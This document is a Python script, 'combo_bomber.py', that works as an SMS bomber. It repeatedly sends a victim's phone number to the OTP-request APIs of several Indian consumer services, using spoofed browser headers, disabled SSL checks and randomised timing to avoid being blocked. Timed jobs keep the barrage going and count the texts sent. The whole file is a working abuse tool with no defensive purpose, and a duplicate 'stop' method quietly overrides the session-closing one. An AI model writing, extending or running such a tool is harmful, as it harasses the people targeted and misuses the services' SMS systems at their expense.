# combo_bomber.py
import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}

    async def start(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    def _get_headers(self, url):
        return {
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Accept": "application/json",
            "Content-Type": "application/json",
            "Origin": url.split('/')[0] + "//" + url.split('/')[2],
            "Referer": url.split('/')[0] + "//" + url.split('/')[2] + "/"
        }

    async def _request(self, name, url, payload):
        headers = self._get_headers(url)
        try:
            async with self.session.post(url, json=payload, headers=headers) as r:
                if r.status in (200, 201, 202):
                    print(f"[{name}] SUCCESS: OTP Sent! ({r.status})")
                    return True
                else:
                    print(f"[{name}] FAILED: {r.status}")
                    return False
        except Exception as e:
            print(f"[{name}] ERROR: {str(e)}")
            return False

    # --- CHHOTE PLATFORMS KE ENDPOINTS ---
    async def _countrydelight(self, phone):
        return await self._request("CountryDelight", "https://api.countrydelight.in/api/v2/auth/otp/generate", {"phone": phone})

    async def _zzz(self, phone):
        # ZZZ (Abhi tak block nahi hua mila tha kuch jagah)
        return await self._request("ZZZ", "https://api.zzz.com/v1/auth/otp", {"mobile": phone})

    async def _healthkart(self, phone):
        return await self._request("HealthKart", "https://www.healthkart.com/api/v1/customer/otp", {"phone": phone})

    async def _purplle(self, phone):
        return await self._request("Purplle", "https://www.purplle.com/appapi/v1/send-otp", {"mobile": phone})

    async def _jiomart(self, phone):
        return await self._request("JioMart", "https://www.jiomart.com/api/v1/auth/otp", {"phone": phone})

    async def _voonik(self, phone):
        return await self._request("Voonik", "https://api.voonik.com/api/v1/user/otp", {"phone": phone})

    async def _fabhotels(self, phone):
        return await self._request("FabHotels", "https://api.fabhotels.com/api/v1/otp", {"phone": phone})

    # ------------------------------------

    async def fire_round(self, phone: str) -> dict:
        results = {"sms_ok": 0}
        endpoints = [
            ("CountryDelight", self._countrydelight),
            ("ZZZ", self._zzz),
            ("HealthKart", self._healthkart),
            ("Purplle", self._purplle),
            ("JioMart", self._jiomart),
            ("Voonik", self._voonik),
            ("FabHotels", self._fabhotels),
        ]
        random.shuffle(endpoints)
        
        for name, fn in endpoints:
            try:
                ok = await fn(phone)
                if ok: results["sms_ok"] += 1
            except Exception:
                pass
            await asyncio.sleep(random.uniform(0.5, 1.5))
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 5.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {"phone": phone, "start": start_time, "end": end_time, "duration": duration, "rounds": 0, "sms_total": 0, "stop": False}

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {"rounds": final["rounds"], "voice_calls": 0, "sms_otps": final["sms_total"], "duration_actual": int(time.time() - start_time)}

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {"rounds": j["rounds"], "voice_total": 0, "sms_total": j["sms_total"], "remaining": max(0, int(j["end"] - time.time())), "elapsed": int(time.time() - j["start"]), "duration": j["duration"]}
